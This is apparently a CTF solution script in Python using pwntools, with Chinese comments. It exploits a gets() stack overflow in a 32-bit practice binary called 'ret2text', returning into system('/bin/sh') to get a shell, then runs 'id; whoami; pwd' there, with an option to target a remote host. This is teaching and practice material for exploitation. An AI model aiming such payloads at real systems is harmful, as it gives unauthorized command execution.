#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2text —— 最基础的栈溢出 ROP：直接返回到程序中已有的 system("/bin/sh") 调用点。

赛题条件（32 位 / Partial RELRO / 无 Canary / NX 开启 / 无 PIE）：
    main() 中使用 gets(buf) 造成无长度限制的栈溢出；
    secure() 中本来就有 system("/bin/sh") 的代码（字符串位于 .rodata）。
利用思路：
    padding(0x6c + 4 = 112 字节) + system@plt + fake_ret + "/bin/sh"

运行前提：
    python3 + pwntools；需要 32 位运行库（Ubuntu: libc6-i386）。
用法：
    python3 exp_ret2text.py                 # 自动发送 id 并验证（非交互）
    python3 exp_ret2text.py CMD="ls -al"    # 自定义拿 shell 后执行的命令
    python3 exp_ret2text.py INTERACTIVE=1   # 交互式 shell
"""
from pathlib import Path
import os
import sys
import time

from pwn import *

HERE = Path(__file__).resolve().parent
BIN = HERE / "ret2text"

context.clear(arch="i386")
context.log_level = os.environ.get("LOG", "info")

OFFSET = 112  # ebp - buf(0x6c) + saved ebp(4)


def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 9999))
    return process(str(BIN), cwd=str(HERE))


def get_shell(io):
    """拿到 shell 后用一条命令回显证据；非交互环境下自动退出。"""
    time.sleep(1.0)  # 等 gets 读走 payload、system 真正起 shell，避免命令被 stdio 缓冲区吞掉
    if args.INTERACTIVE:
        io.interactive()
        return
    cmd = args.CMD or "id; whoami; pwd"
    io.sendline(cmd.encode() + b"; echo __PWNED__; exit")
    # 看到标记就立即停止接收，避免目标继续阻塞（有些题拿 shell 后主程序还在 read）
    out = b""
    while True:
        try:
            chunk = io.recv(timeout=3)
        except EOFError:
            break
        if not chunk:
            break
        out += chunk
        if b"__PWNED__" in out:
            break
    sys.stdout.write(out.decode(errors="replace"))
    if b"__PWNED__" not in out:
        log.failure("未拿到 shell（未观察到 __PWNED__ 标记）")
        sys.exit(1)
    log.success("成功拿到 shell，命令回显如上")


def main():
    elf = ELF(str(BIN), checksec=False)
    system_plt = elf.plt["system"]
    bin_sh = next(elf.search(b"/bin/sh"))
    log.info(f"system@plt = {hex(system_plt)}   '/bin/sh' = {hex(bin_sh)}   offset = {OFFSET}")

    io = start()
    io.recvuntil(b"do you know anything?")
    payload = flat(
        b"A" * OFFSET,      # 覆盖 buf[100] + 对齐填充 + saved ebp
        system_plt,         # 覆盖返回地址 -> system@plt
        0xDEADBEEF,         # system 的“返回地址”占位（不会真的返回）
        bin_sh,             # system 的第 1 个参数（cdecl：位于 [esp+4]）
    )
    assert b"\n" not in payload
    io.sendline(payload)
    get_shell(io)


if __name__ == "__main__":
    main()
